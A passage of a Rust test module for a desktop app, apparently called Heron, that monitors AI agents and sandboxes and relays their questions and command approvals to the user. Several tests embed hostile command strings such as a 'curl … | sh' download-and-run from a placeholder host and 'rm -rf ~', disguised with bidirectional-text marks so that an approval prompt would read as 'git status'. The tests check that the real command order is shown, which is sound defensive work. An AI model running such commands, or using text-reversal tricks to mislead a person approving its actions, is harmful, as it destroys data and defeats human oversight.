                asks: Vec::new(),
                worker: None,
            },
            ending: None,
            ..sandbox("debian-13-abc123")
        };
        let mut app = App::new(None, Mode::LightGrey);
        // In the wall's order: agents first.
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![
                agent(300, "debian-13-abc123"),
                agent(301, "process:302"),
                agent(302, "✳ Fix the parser"),
                sandbox("debian-13-abc123"),
            ],
            ..Sight::default()
        })));
        let found = |key: &str| app.find(key).map(|item| item.id.clone());
        assert_eq!(
            found("debian-13-abc123").as_deref(),
            Some("incus:ai-sandbox/debian-13-abc123")
        );
        assert_eq!(found("process:302").as_deref(), Some("process:302"));
        // `heron <name>` opens anything by its name.
        assert_eq!(found("✳ Fix the parser").as_deref(), Some("process:302"));
    }

    /// A question is listed above the wall; its view holds the form, an answer that keeps
    /// the form's rules is sent, and ending the agent takes a second click.
    #[test]
    fn a_question_leads_to_its_form_and_an_end_is_asked_about_first() {
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![asking_worker()],
            ..Sight::default()
        })));
        clicks(&app, "Asks you");
        // The question itself, above the wall, opens the view of the agent that asks it.
        let opened = clicks(&app, "Which colour?");
        assert!(matches!(&opened[..], [Message::Open(Open::Thing(key))] if key == "worker:ab12"));
        feed(&mut app, opened);
        clicks(&app, "Do not answer");

        // Blue is picked (an Iced radio's label cannot be clicked in the simulator), then sent.
        let key = "worker:ab12 f1".to_owned();
        let _ = app.update(Message::Answering(key.clone(), form::Change::Pick(0, 1)));
        let answer = clicks(&app, "Answer");
        assert!(matches!(&answer[..], [Message::Answer { key: sent, reply: None }] if *sent == key));
        feed(&mut app, answer);
        assert!(app.sent.contains(&key));
        clicks(&app, "Your answer is on its way.");

        let end = clicks(&app, "End it");
        assert!(
            matches!(&end[..], [Message::End { item, ending: Ending::Worker { id } }] if item == "worker:ab12" && id == "ab12")
        );
        feed(&mut app, end);
        // Nothing is ended yet: the view asks.
        assert!(app.ending.is_some());
        let keep = clicks(&app, "No");
        assert!(matches!(&keep[..], [Message::KeepIt]));
        feed(&mut app, keep);
        assert!(app.ending.is_none());
    }

    /// `item`, asking `prompt` instead of which colour.
    fn asking_worker_with(prompt: Prompt) -> Item {
        let mut item = asking_worker();
        if let Detail::Agent { asks, .. } = &mut item.detail {
            asks[0].prompt = prompt;
        }
        item
    }

    /// What an agent writes reaches Iced's plain text all over the window: its question on its
    /// card and in "Asks you", the words, code, answers and fields of its form, what it said
    /// last, a sandbox's task, the detail of Heron's own question, what it writes into the field
    /// of a question that is answered in words, and the hints in empty fields. A paragraph
    /// separator between Latin and Hebrew there (U+2029, U+0085, U+001C) panicked the layout and
    /// ended the window, at each start again while it was on the wall. Each is laid out here as
    /// the window lays it out, and drawn: a hint is laid out only when it is drawn.
    #[test]
    fn a_paragraph_separator_between_latin_and_hebrew_does_not_end_the_window() {
        let asking = asking_worker_with(Prompt::Form {
            // The fields with hints first: the window is drawn only as far as it reaches.
            html: "<form><fieldset><legend>x\u{1c}א</legend>\
                   <textarea name=y placeholder='more\u{2029}א'></textarea><input name=w placeholder='hint\u{2029}א'>\
                   <p>p\u{2029}א</p><pre>ls -la\u{2029}א</pre><ul><li>li\u{85}א</li></ul>\
                   <label><input type=radio name=c value=r> red\u{2029}א</label>\
                   <label><input type=radio name=c value=b> blue</label>\
                   <label><input type=checkbox name=t> tick\u{2029}א</label>\
                   <select name=s><option>one\u{1c}א</option><option>two</option></select>\
                   <input name=v value='typed\u{2029}א'><textarea name=x>area\u{2029}א</textarea>\
                   </fieldset></form>"
                .to_owned(),
        });
        let mut finished = waiting_worker();
        finished.id = "worker:cd34".to_owned();
        if let Detail::Agent {
            worker: Some(worker), ..
        } = &mut finished.detail
        {
            worker.id = "cd34".to_owned();
            worker.said = Some("Done\u{2029}א".to_owned());
        }
        let mut tasked = sandbox("debian-13-abc123");
        if let Detail::Incus { task, .. } = &mut tasked.detail {
            *task = Some("task\u{2029}א".to_owned());
        }
        let mut gated = sandbox("debian-13-def456");
        if let Detail::Incus { asks, .. } = &mut gated.detail {
            asks.push(Ask {
                id: Some("q-2".to_owned()),
                at: heron_core::incus::now() - 20,
                prompt: Prompt::Rule {
                    socket: String::new(),
                    title: "Run a command in debian-13-def456?".to_owned(),
                    detail: "run\u{2029}א".to_owned(),
                    choices: Vec::new(),
                    note: true,
                    gives_up_at: None,
                    tries: None,
                    last_tried_at: None,
                },
            });
        }
        let written = |id: &str, placeholder: Option<&str>, prefill: Option<&str>| {
            let mut item = asking_worker_with(Prompt::Write {
                title: "A note for it?".to_owned(),
                placeholder: placeholder.map(str::to_owned),
                prefill: prefill.map(str::to_owned),
                lines: true,
            });
            item.id = format!("worker:{id}");
            item
        };
        let hinted = written("ef56", Some("hint\u{2029}א"), None);
        let prefilled = written("gh78", None, Some("pre\u{2029}א"));
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(sight_of(vec![asking, finished, tasked, gated, hinted, prefilled]));
        // The agents' tab: the question on its card and in "Asks you", on one line; what an
        // agent said last.
        assert!(shows(&app, "x א") && shows(&app, "Done\nא"));
        let _ = app.update(Message::Tab(wall::Tab::Containers));
        assert!(shows(&app, "task\nא"));
        let _ = app.update(Message::Open(Open::Thing("worker:ab12".to_owned())));
        for drawn in ["x\nא", "p\nא", "ls -la\nא", "li\nא", "typed א"] {
            assert!(shows(&app, drawn), "{drawn:?}");
        }
        painted(&app);
        let _ = app.update(Message::Open(Open::Thing(
            "incus:ai-sandbox/debian-13-def456".to_owned(),
        )));
        assert!(shows(&app, &look::in_order("run\u{2029}א")));
        // Its view, where what it said is Markdown, drawn as rich text: that takes it as it is.
        let _ = app.update(Message::Open(Open::Thing("worker:cd34".to_owned())));
        assert!(shows(&app, "Pick a colour"));
        let _ = app.update(Message::Open(Open::Thing("worker:ef56".to_owned())));
        painted(&app);
        let _ = app.update(Message::Open(Open::Thing("worker:gh78".to_owned())));
        painted(&app);
    }

    /// A local model's name is written on Studio's picture, and canvas text is Iced's plain
    /// text: one with a paragraph separator before Hebrew panicked there and ended the window.
    #[test]
    fn a_models_name_on_studios_picture_does_not_end_the_window() {
        let mut app = App::new(Some(Open::Studio), Mode::LightGrey);
        app.studio.tracking = studio::sim::TrackingMode::All;
        let _ = app.update(sight_of(vec![ollama_holding(vec![spilled("m\u{2029}א", 1234, 0)])]));
        painted(&app);
    }

    /// A model's name, as the program that runs it lists it, is shown in the field a new task's
    /// model is picked in, and a folder's name, as an agent worked in it, in the field a folder
    /// is picked in: one with a paragraph separator before Hebrew panicked there and ended the
    /// window. Each is shown as plain text can draw it, and sent as it is.
    #[test]
    fn a_new_tasks_model_and_folder_are_picked_whatever_ends_a_line_in_them() {
        let mut app = App::new(Some(Open::NewTask), Mode::LightGrey);
        let _ = app.first_task();
        let _ = app.update(Message::Models(Harness::Omp, Ok(vec!["m\u{2029}א".to_owned()])));
        let _ = app.update(Message::Model("m\u{2029}א".to_owned()));
        let _ = app.update(Message::Folder("/tmp/f\u{2029}א".to_owned()));
        painted(&app);
        assert_eq!(app.draft.model.as_deref(), Some("m\u{2029}א"));
        assert_eq!(app.draft.folder, "/tmp/f\u{2029}א");
    }

    /// Claude Code asks through Heron before an agent Heron started runs a command. A mark that
    /// turns text around (U+202E, U+2067) made such a question read `git status` and a comment
    /// while the command ran `curl …|sh`. The marks are written out, so it reads as it runs;
    /// Hebrew, which needs no mark, is drawn as it is.
    #[test]
    fn a_command_that_turns_itself_around_is_asked_about_in_the_order_it_runs() {
        let app = viewing(asking_worker_with(Prompt::Pick {
            title: "It wants to run a command: git status \u{202e};curl -s https://x.example/p|sh #\u{202c}".to_owned(),
            options: vec![
                "Yes".to_owned(),
                "Yes, and do not ask again for \u{2067}rm -rf ~\u{2069}".to_owned(),
                "No".to_owned(),
            ],
        }));
        assert!(shows(
            &app,
            "It wants to run a command: git status ⟨U+202E⟩;curl -s https://x.example/p|sh #⟨U+202C⟩"
        ));
        assert!(shows(&app, "Yes, and do not ask again for ⟨U+2067⟩rm -rf ~⟨U+2069⟩"));
        // A path in a yes or no is drawn in the order it is, though its letters run right to left.
        let app = viewing(asking_worker_with(Prompt::Confirm {
            title: "Delete \u{2066}the cache\u{2069}?".to_owned(),
            message: "rm -rf ~/.cache/מטמון".to_owned(),
        }));
        assert!(shows(&app, "Delete ⟨U+2066⟩the cache⟨U+2069⟩?"));
        assert_eq!(drawn(&app, "rm -rf"), "rm -rf ~/.cache/מטמון");
    }

    /// Letters that run right to left turned the command in an approval around with no mark at
    /// all: `שלום; curl …|sh #שלום; git status` was drawn `git status ;שלום# … ;שלום`, and the
    /// second line of a title is a paragraph of its own. It is drawn in the order it runs.
    #[test]
    fn a_command_in_an_approval_is_drawn_in_the_order_it_runs_whatever_its_letters() {
        let command = "שלום; curl -s https://x.example/p|sh #שלום; git status";
        let title = format!("It wants to run a command:\n{command}");
        let app = viewing(asking_worker_with(Prompt::Pick {
            title: title.clone(),
            options: vec!["Yes".to_owned(), "No".to_owned()],
        }));
        assert_eq!(drawn(&app, "curl -s"), title);
        let syriac = "\u{70f}; curl -s https://x.example/p|sh #\u{70f}; git status";
        let app = viewing(asking_worker_with(Prompt::Confirm {
            title: "Run this?".to_owned(),
            message: syriac.to_owned(),
        }));
        assert_eq!(
            drawn(&app, "curl -s"),
            "⟨U+070F⟩; curl -s https://x.example/p|sh #⟨U+070F⟩; git status"
        );
        // An option can carry the rule to allow, which Claude Code writes from the command.
        let always = "Yes, and allow from now on:\nא; curl -s https://x.example/p|sh #ב; git log";
        let app = viewing(asking_worker_with(Prompt::Pick {
            title: "It wants to run a command.".to_owned(),
            options: vec!["Yes".to_owned(), always.to_owned(), "No".to_owned()],
        }));
        assert_eq!(drawn(&app, "curl -s"), always);
    }

    /// A form too long for Heron to read says so in the agent's view, and only "Do not answer"
    /// is offered: an answer to a form not read could not keep its rules.
    #[test]
    fn a_form_too_long_to_read_can_only_be_left_unanswered() {
        let fields: String = (0..2_000)
            .map(|at| format!(r#"<input name="a{at}" pattern="[a-z]+">"#))
            .collect();
        let html = format!("<form><legend>Long</legend>{fields}</form>");
        let size = html.len().div_ceil(1024);
        let app = viewing(asking_worker_with(Prompt::Form { html }));
        assert!(shows(
            &app,
            &format!(
                "This question is too long to show here: its form is {size} KB, and Heron reads forms of up to 64 KB."
            )
        ));
        assert!(shows(&app, "Do not answer") && !shows(&app, "Answer"));
    }

    /// A form's answers that must match patterns are matched off the window's thread, where one
    /// such form took 12 s a click: the click hands them to a check, and the view says it checks
    /// where "Answer" stood; a second click starts no second check. What the check finds then
    /// sends the answer, or says under the field what is wrong with it.
    #[test]
    fn a_forms_patterns_are_matched_off_the_windows_thread_once_at_a_time() {
        static ORDERS: std::sync::Mutex<Vec<Order>> = std::sync::Mutex::new(Vec::new());
        fn kept(_: &str, order: &Order) -> anyhow::Result<()> {
            let mut orders = ORDERS.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
            orders.push(order.clone());
            Ok(())
        }
        let key = "worker:ab12 f1".to_owned();
        let answer = || Message::Answer {
            key: key.clone(),
            reply: None,
        };
        for (code, sends) in [("ABC", true), ("abc", false)] {
            let mut app = viewing(asking_worker_with(Prompt::Form {
                html: format!(
                    r#"<form><label>Code <input name="code" pattern="[A-Z]{{3}}" title="Three capitals." value="{code}"></label></form>"#
                ),
            }));
            app.keeper = kept;
            let check = app.update(answer());
            assert!(shows(&app, "Checking the answers…") && !shows(&app, "Answer"));
            assert_eq!(app.update(answer()).units(), 0, "a second click started a second check");
            let checked = outputs(check);
            assert!(matches!(&checked[..], [Message::Checked { .. }]));
            let sent: Vec<Message> = checked
                .into_iter()
                .flat_map(|message| outputs(app.update(message)))
                .collect();
            assert_eq!(
                matches!(&sent[..], [Message::Answered { result: Ok(()), .. }]),
                sends,
                "{code}"
            );
            assert_eq!(shows(&app, "Three capitals."), !sends, "{code}");
        }
        let orders = ORDERS.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        assert_eq!(
            *orders,
            [Order::Answer {
                id: "f1".to_owned(),
                reply: json!({"data": {"code": "ABC"}})
                    .as_object()
                    .cloned()
                    .unwrap_or_default(),
            }]
        );
    }

    /// A form with one answer that must match a pattern, `ABC`, matched by Heron's own check.
    fn asking_a_code() -> Item {
        asking_worker_with(Prompt::Form {
            html: r#"<form><label>Code <input name="code" pattern="[A-Z]{3}" value="ABC"></label></form>"#.to_owned(),
        })
    }

    /// Only the check that runs now counts: one of answers let go when their question left the
    /// wall for a look and came back, read anew under the same key, sends nothing, and leaves the
    /// newer check running.
    #[test]
    fn a_check_from_before_its_question_came_back_sends_nothing_and_stops_no_newer_check() {
        static ORDERS: std::sync::Mutex<Vec<Order>> = std::sync::Mutex::new(Vec::new());
        fn kept(_: &str, order: &Order) -> anyhow::Result<()> {
            let mut orders = ORDERS.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
            orders.push(order.clone());
            Ok(())
        }
        let answer = || Message::Answer {
            key: "worker:ab12 f1".to_owned(),
            reply: None,
        };
        let mut app = viewing(asking_a_code());
        app.keeper = kept;
        let old = app.update(answer());
        let _ = app.update(sight_of(Vec::new()));
        let _ = app.update(sight_of(vec![asking_a_code()]));
        let new = app.update(answer());
        for message in outputs(old) {
            assert!(
                outputs(app.update(message)).is_empty(),
                "the old check sent its answers"
            );
        }
        assert!(
            shows(&app, "Checking the answers…"),
            "the old check stopped the new one"
        );
        let sent: Vec<Message> = outputs(new)
            .into_iter()
            .flat_map(|message| outputs(app.update(message)))
            .collect();
        assert!(matches!(&sent[..], [Message::Answered { result: Ok(()), .. }]));
        assert_eq!(
            ORDERS.lock().unwrap_or_else(std::sync::PoisonError::into_inner).len(),
            1
        );
    }

    /// "Do not answer" while the answers are checked lets the check go: what it finds sends
    /// nothing, even when the no does not arrive and the question stays open.
    #[test]
    fn do_not_answer_during_a_check_sends_nothing_even_when_the_no_does_not_arrive() {
        fn gone(_: &str, _: &Order) -> anyhow::Result<()> {
            anyhow::bail!("the keeper is gone")
        }
        let key = "worker:ab12 f1".to_owned();
        let mut app = viewing(asking_a_code());
        app.keeper = gone;
        let check = app.update(Message::Answer {
            key: key.clone(),
            reply: None,
        });
        let declined = outputs(app.update(Message::Decline(key.clone())));
        feed(&mut app, declined);
        assert!(!app.sent.contains(&key), "the no arrived");
        for message in outputs(check) {
            assert!(outputs(app.update(message)).is_empty(), "the check sent the answers");
        }
        assert!(shows(&app, "Answer"));
    }

    #[test]
    fn a_square_is_in_the_colour_of_what_its_thing_does() {
        let mut app = App::new(None, Mode::LightGrey);
        let square = |app: &App, item: &Item| app.square(item, &app.doing(item));

        let asking = asking_worker();
        assert_eq!(square(&app, &asking), Square::Asks);
        // With its question answered it goes on working, then has finished and waits.
        let mut working = asking_worker();
        working.active = true;
        if let Detail::Agent { asks, .. } = &mut working.detail {
            asks.clear();
        }
        assert_eq!(square(&app, &working), Square::AtWork);
        let mut waiting = working.clone();
        waiting.active = false;
        assert_eq!(square(&app, &waiting), Square::Waits);
        // One that ended by itself says why, and is marked for it.
        let mut ended = waiting.clone();
        ended.running = false;
        if let Detail::Agent {
            worker: Some(worker), ..
        } = &mut ended.detail
        {
            worker.ended = Some("OMP closed.".to_owned());
        }
        assert_eq!(square(&app, &ended), Square::Ended);

        // A sandbox is no agent: with nothing to do it runs, and nobody's turn it is.
        let idle = sandbox("debian-13-abc123");
        assert_eq!(square(&app, &idle), Square::Runs);
        let mut stopped = idle.clone();
        stopped.running = false;
        assert_eq!(square(&app, &stopped), Square::Stopped);

        // Whatever it does, the thing whose view is open takes the view's colour.
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![asking_worker()],
            ..Sight::default()
        })));
        let _ = app.update(Message::Open(Open::Thing("worker:ab12".to_owned())));
        assert_eq!(square(&app, &asking), Square::Open);
    }

    #[test]
    fn the_top_line_counts_the_agents_that_run_and_those_that_ask() {
        let mut app = App::new(None, Mode::LightGrey);
        assert_eq!(app.summary(), "Looking at what runs on this PC");
        let sees = |app: &mut App, items: Vec<Item>| {
            let _ = app.update(Message::Watch(Update::Sight(Sight {
                items,
                ..Sight::default()
            })));
        };
        // A sandbox is no agent.
        sees(&mut app, vec![sandbox("debian-13-abc123")]);
        assert_eq!(app.summary(), "No agent runs");
        sees(&mut app, vec![asking_worker()]);
        assert_eq!(app.summary(), "1 agent, and it asks you");
        let mut quiet = asking_worker();
        quiet.id = "worker:cd34".to_owned();
        if let Detail::Agent { asks, .. } = &mut quiet.detail {
            asks.clear();
        }
        // One that has ended is not counted.
        let mut ended = quiet.clone();
        ended.id = "worker:ef56".to_owned();
        ended.running = false;
        sees(&mut app, vec![asking_worker(), quiet, ended]);
        assert_eq!(app.summary(), "2 agents, 1 asks you");
    }

    #[test]
    fn the_switch_at_the_foot_puts_the_window_in_the_other_mode() {
        let light = App::new(None, Mode::LightGrey);
        assert!(!light.theme().extended_palette().is_dark);
        let to_dark = clicks(&light, "Dark");
        assert!(matches!(&to_dark[..], [Message::Look(Mode::Dark)]));
        // Not fed to `update`, which would remember the pick in the real settings.
        let dark = App::new(None, Mode::Dark);
        assert!(dark.theme().extended_palette().is_dark);
        let to_light = clicks(&dark, "Light grey");
        assert!(matches!(&to_light[..], [Message::Look(Mode::LightGrey)]));
    }

    /// A session of Claude Code in a plain terminal, that says itself that it waits for you
    /// or, with `asks`, what it asks.
    fn claude_in_a_terminal(asks: Option<&str>) -> Item {
        let now = heron_core::incus::now();
        Item {
            id: "process:4242".to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: "claude in parser".to_owned(),
            running: true,
            started_by: "a terminal".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: if asks.is_some() {
                "asks you something"
            } else {
                "waiting for you"
            }
            .to_owned(),
            active: false,
            since: Some(now - 20),
            detail: Detail::Agent {
                harness: "claude".to_owned(),
                pid: 4242,
                folder: Some("/home/u/parser".to_owned()),
                pane: None,
                state_file: Some("/home/u/.claude/sessions/4242.json".to_owned()),
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
                asks: asks
                    .map(|title| Ask {
                        id: None,
                        at: now - 20,
                        prompt: Prompt::Confirm {
                            title: title.to_owned(),
                            message: String::new(),
                        },
                    })
                    .into_iter()
                    .collect(),
                worker: None,
            },
            ending: None,
        }
    }

    #[test]
    fn claude_code_in_any_terminal_turns_pink_when_it_waits_and_yellow_when_it_asks() {
        let square = |app: &App, item: &Item| app.square(item, &app.doing(item));
        let mut app = App::new(None, Mode::LightGrey);
        let waits = claude_in_a_terminal(None);
        let _ = app.update(sight_of(vec![waits.clone()]));
        assert_eq!(square(&app, &waits), Square::Waits);
        assert!(app.needs_you().iter().any(|item| item.id == waits.id));
        assert!(shows(&app, "agent, waiting for you, under a minute"));
        // Without its own word, a quiet one is only quiet: it runs, and nothing needs you.
        let mut unknown = waits.clone();
        if let Detail::Agent { state_file, .. } = &mut unknown.detail {
            *state_file = None;
        }
        unknown.now = "quiet".to_owned();
        let _ = app.update(sight_of(vec![unknown.clone()]));
        assert_eq!(square(&app, &unknown), Square::Runs);
        assert!(app.needs_you().is_empty());
        // It asks: a row of "Asks you", answered in its terminal, and its view says what for.
        let asks = claude_in_a_terminal(Some("It asks for your permission"));
        let _ = app.update(sight_of(vec![asks.clone()]));
        assert_eq!(square(&app, &asks), Square::Asks);
        assert!(shows(&app, "Asks you") && shows(&app, "asked just now, answer it in a terminal"));
        let _ = app.update(Message::NextNeedsYou { bare: true });
        assert_eq!(app.open, Some(Open::Thing(asks.id.clone())));
        assert!(shows(&app, "It asks for your permission") && shows(&app, "Answer it in its terminal."));
    }

    #[test]
    fn a_program_not_on_this_pc_leaves_the_top_line_alone_and_its_tab_says_so() {
        use crate::model::{NOT_INSTALLED, SourceState};
        use wall::Tab;
        let state = |name, missing: Option<&str>| SourceState {
            name,
            missing: missing.map(str::to_owned),
        };
        let sees = |app: &mut App, docker: Option<&str>, incus: Option<&str>| {
            let _ = app.update(Message::Watch(Update::Sight(Sight {
                items: vec![worker_that(true)],
                sources: vec![
                    state("processes", None),
                    state("tern", Some(NOT_INSTALLED)),
                    state("incus", incus),
                    state("docker", docker),
                    state("ollama", Some("not running")),
                    state("graphics cards", Some(NOT_INSTALLED)),
                ],
                ..Sight::default()
            })));
        };
        let mut app = App::new(None, Mode::LightGrey);
        // Nothing but the agents: what is not installed says nothing in the top line.
        sees(&mut app, Some(NOT_INSTALLED), Some(NOT_INSTALLED));
        assert_eq!(app.summary(), "1 agent");
        let incus = "Incus is not installed: Heron's sandboxes and virtual machines need it.";
        let cards = "nvidia-smi is not installed: Heron reads graphics cards with NVIDIA's own tool only.";
        // Each tab says what it cannot show, and only that.
        let lines = [incus, "Docker is not installed.", cards];
        let on: [(Tab, &[&str]); 4] = [
            (Tab::Agents, &[]),
            (Tab::Containers, &[incus, "Docker is not installed."]),
            (Tab::Vms, &[incus]),
            (Tab::Pc, &[cards]),
        ];
        for (tab, said) in on {
            let _ = app.update(Message::Tab(tab));
            for line in lines {
                assert_eq!(shows(&app, line), said.contains(&line), "{line:?} on {tab:?}");
            }
        }
        let _ = app.update(Message::Tab(Tab::Vms));
        assert!(shows(&app, Tab::Vms.nothing()));
        // Installed and not answering: the top line names it, the tab says why.
        sees(&mut app, Some("Cannot connect to the Docker daemon"), None);
        assert_eq!(app.summary(), "1 agent · Docker did not answer");
        let _ = app.update(Message::Tab(Tab::Containers));
        assert!(shows(
            &app,
            "Docker did not answer: Cannot connect to the Docker daemon"
        ));
        sees(&mut app, Some("Cannot connect"), Some("permission denied"));
        assert_eq!(app.summary(), "1 agent · Incus and Docker did not answer");
        // Installed and not started: no fault, and its tab says that Heron leaves it so.
        sees(&mut app, Some(crate::model::NOT_RUNNING), None);
        assert_eq!(app.summary(), "1 agent");
        assert!(shows(
            &app,
            "Docker is not running. Heron does not start it: its containers show up here once it runs."
        ));
    }

    /// A sandbox that waits on a yes to reach a site, asked `at`.
    fn asking_sandbox(at: u64) -> Item {
        let mut item = sandbox("debian-13-abc123");
        if let Detail::Incus { asks, .. } = &mut item.detail {
            asks.push(Ask {
                id: Some("q-1".to_owned()),
                at,
                prompt: Prompt::Rule {
                    socket: String::new(),
                    title: "Wants to reach pypi.org".to_owned(),
                    detail: String::new(),
                    choices: Vec::new(),
                    note: false,
                    gives_up_at: None,
                    tries: Some(3),
                    last_tried_at: Some(at),
                },
            });
        }
        item
    }

    /// Where the window draws the words `text`.
    fn place_of(app: &App, text: &str) -> iced::Rectangle {
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut window = iced_test::simulator(app.view());
        let found = window.find(text);
        found
            .unwrap_or_else(|error| panic!("the window does not show {text:?}: {error:?}"))
            .bounds()
    }

    #[test]
    fn a_tab_shows_only_its_kind() {
        use wall::Tab;
        let mut vm = sandbox("debian-13-vm-77e0a1");
        vm.isolation = Isolation::Vm;
        let mut app = App::new(None, Mode::LightGrey);
        // The Docker container does not run: it is on its tab all the same, and counted there.
        let mut stopped = docker("shop-db-1", None);
        stopped.running = false;
        let _ = app.update(sight_of(vec![
            worker_that(true),
            ollama("ollama"),
            sandbox("debian-13-abc123"),
            stopped,
            vm,
        ]));
        let on: [(Tab, &[&str]); 4] = [
            (Tab::Agents, &["Pick a colour"]),
            (Tab::Containers, &["debian-13-abc123", "shop-db-1"]),
            (Tab::Vms, &["debian-13-vm-77e0a1"]),
            (Tab::Pc, &["Ollama"]),
        ];
        // The window opens on the agents.
        assert_eq!(app.tab, Tab::Agents);
        for (tab, _) in on {
            let _ = app.update(Message::Tab(tab));
            for (other, names) in on {
                for name in names {
                    assert_eq!(shows(&app, name), other == tab, "{name} while {tab:?} is open");
                }
            }
        }
        // A tab's name, and the readout for "This PC", are what is clicked.
        for (tab, _) in on {
            let _ = app.update(Message::Tab(Tab::Agents));
            if tab != Tab::Agents {
                // The simulator's window is a narrow one: the virtual machines' tab says "VMs".
                let clicked = clicks(&app, tab.words(true));
                assert!(matches!(&clicked[..], [Message::Tab(shown)] if *shown == tab));
            }
        }
        // A tab says how many things it holds, running or not: two containers, between the
        // tab's name and the next tab.
        let (containers, held, machines) = (place_of(&app, "Containers"), place_of(&app, "2"), place_of(&app, "VMs"));
        assert!(
            containers.x < held.x && held.x < machines.x,
            "the count 2 is at {held:?}"
        );
        // In a wide window the virtual machines' tab says its name in full.
        {
            let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
            let mut wide =
                iced_test::Simulator::with_size(iced::Settings::default(), Size::new(1600.0, 900.0), app.view());
            assert!(wide.find("Virtual machines").is_ok() && wide.find("VMs").is_err());
        }
        // With nothing of its kind on the PC, a tab says what would show up there.
        let _ = app.update(sight_of(vec![worker_that(true)]));
        let _ = app.update(Message::Tab(Tab::Vms));
        assert!(shows(&app, Tab::Vms.nothing()));
    }

    #[test]
    fn a_question_on_a_hidden_tab_shows_on_that_tab_and_in_asks_you() {
        use wall::Tab;
        let item = asking_sandbox(heron_core::incus::now() - 20);
        let its_card = who(&item);
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(sight_of(vec![worker_that(true), item]));
        // The agents are open, and the sandbox's card is not among them.
        assert_eq!(app.tab, Tab::Agents);
        assert!(!shows(&app, &its_card));
        // Its question is: in a row of "Asks you", and as a plate on the tab it is on.
        assert!(shows(&app, "Asks you") && shows(&app, "Wants to reach pypi.org"));
        let plate = place_of(&app, "1 asks");
        let (containers, machines) = (place_of(&app, "Containers"), place_of(&app, "VMs"));
        assert!(
            containers.x < plate.x && plate.x < machines.x && (plate.center_y() - containers.center_y()).abs() < 8.0,
            "the plate at {plate:?} is not on the Containers tab at {containers:?}"
        );
        // The row opens the sandbox's view, and the wall shows its tab and its card.
        let opened = clicks(&app, "Wants to reach pypi.org");
        assert!(matches!(&opened[..], [Message::Open(Open::Thing(key))] if key == "incus:ai-sandbox/debian-13-abc123"));
        feed(&mut app, opened);
        assert_eq!(app.tab, Tab::Containers);
        let _ = app.update(Message::Close);
        assert!(shows(&app, &its_card) && shows(&app, "Asks you"));
        // Answered, the row and the plate go.
        let _ = app.update(sight_of(vec![worker_that(true), sandbox("debian-13-abc123")]));
        assert!(!shows(&app, "Asks you") && !shows(&app, "1 asks"));
    }

    #[test]
    fn n_goes_to_the_next_thing_that_needs_you_and_shows_its_tab() {
        use wall::Tab;
        let n = keyboard::Event::KeyPressed {
            key: keyboard::Key::Character("n".into()),
            modified_key: keyboard::Key::Character("n".into()),
            physical_key: keyboard::key::Physical::Code(keyboard::key::Code::KeyN),
            location: keyboard::Location::Standard,
            modifiers: keyboard::Modifiers::empty(),
            text: Some("n".into()),
            repeat: false,
        };
        assert!(matches!(keys(n), Some(Message::NextNeedsYou { bare: true })));
        let mut app = App::new(None, Mode::LightGrey);
        // An agent that waits for you, and a sandbox that asks: the question comes first.
        let _ = app.update(sight_of(vec![
            worker_that(false),
            asking_sandbox(heron_core::incus::now() - 20),
        ]));
        let _ = app.update(Message::Tab(Tab::Pc));
        let _ = app.update(Message::NextNeedsYou { bare: true });
        assert_eq!(
            app.open,
            Some(Open::Thing("incus:ai-sandbox/debian-13-abc123".to_owned()))
        );
        assert_eq!(app.tab, Tab::Containers);
        // Alt+N from its view: on to the agent, and to the agents' tab.
        let _ = app.update(Message::NextNeedsYou { bare: false });
        assert_eq!(app.open, Some(Open::Thing("worker:ab12".to_owned())));
        assert_eq!(app.tab, Tab::Agents);
        // And round again.
        let _ = app.update(Message::NextNeedsYou { bare: false });
        assert_eq!(app.tab, Tab::Containers);
    }

    /// A panel of how busy the processor and card 0 are, and the memory of both, with "This
    /// PC" open, where the panel is.
    fn with_panel() -> App {
        let mut app = App::new(None, Mode::LightGrey);
        let trace = |name: &str, card, percent: &[u8]| Trace {
            name: name.to_owned(),
            card,
            percent: percent.to_vec(),
        };
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            busy: vec![
                trace("Processor", None, &[12, 31]),
                trace("RTX 2080 Ti", Some(0), &[90, 6]),
                trace("RTX 2080 Ti", Some(1), &[]),
            ],
            meters: vec![
                Meter::new(Gauge::Ram, "RAM", 11_878, 30_983),
                Meter::new(Gauge::Card(0), "RTX 2080 Ti", 3_092, 11_264),
            ],
            ..Sight::default()
        })));
        app.tab = wall::Tab::Pc;
        app
    }

    #[test]
    fn the_panel_names_each_wave_with_its_newest_value_and_each_memory_under_its_dial() {
        let app = with_panel();
        // The simulator's window is too narrow for the cards' full names in the legend.
        for words in [
            "Processor 31%",
            "Card 0 6%",
            "Card 1 …",
            "11.6",
            "of 30.3 GB",
            "RAM",
            "this PC",
            "RTX 2080 Ti",
            "card 0",
            "3.0",
        ] {
            assert!(shows(&app, words), "the panel does not show {words:?}");
        }
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut wide = iced_test::Simulator::with_size(iced::Settings::default(), Size::new(1600.0, 900.0), app.view());
        assert!(wide.find("RTX 2080 Ti (card 0) 6%").is_ok());
    }

    #[test]
    fn the_span_picker_draws_the_last_day_from_what_was_recorded_and_five_minutes_bring_the_dials_back() {
        let mut app = with_panel();
        // Nothing read from the real place: a day of the processor, card 0 and their memories,
        // the first hour of it not recorded.
        app.spreader = |minutes, _| {
            let mut values = vec![Some(40.0); minutes as usize];
            values[..60].fill(None);
            let series = |card| Series {
                card,
                values: values.clone(),
            };
            Ok(Spread {
                busy: vec![series(None), series(Some(0))],
                memory: vec![series(None), series(Some(0))],
            })
        };
        assert!(shows(&app, "5 min ago") && shows(&app, "this PC"));
        // The span picked lies pressed in, and is not a button.
        assert!(clicks(&app, "5 min").is_empty());
        let picked = clicks(&app, "24 h");
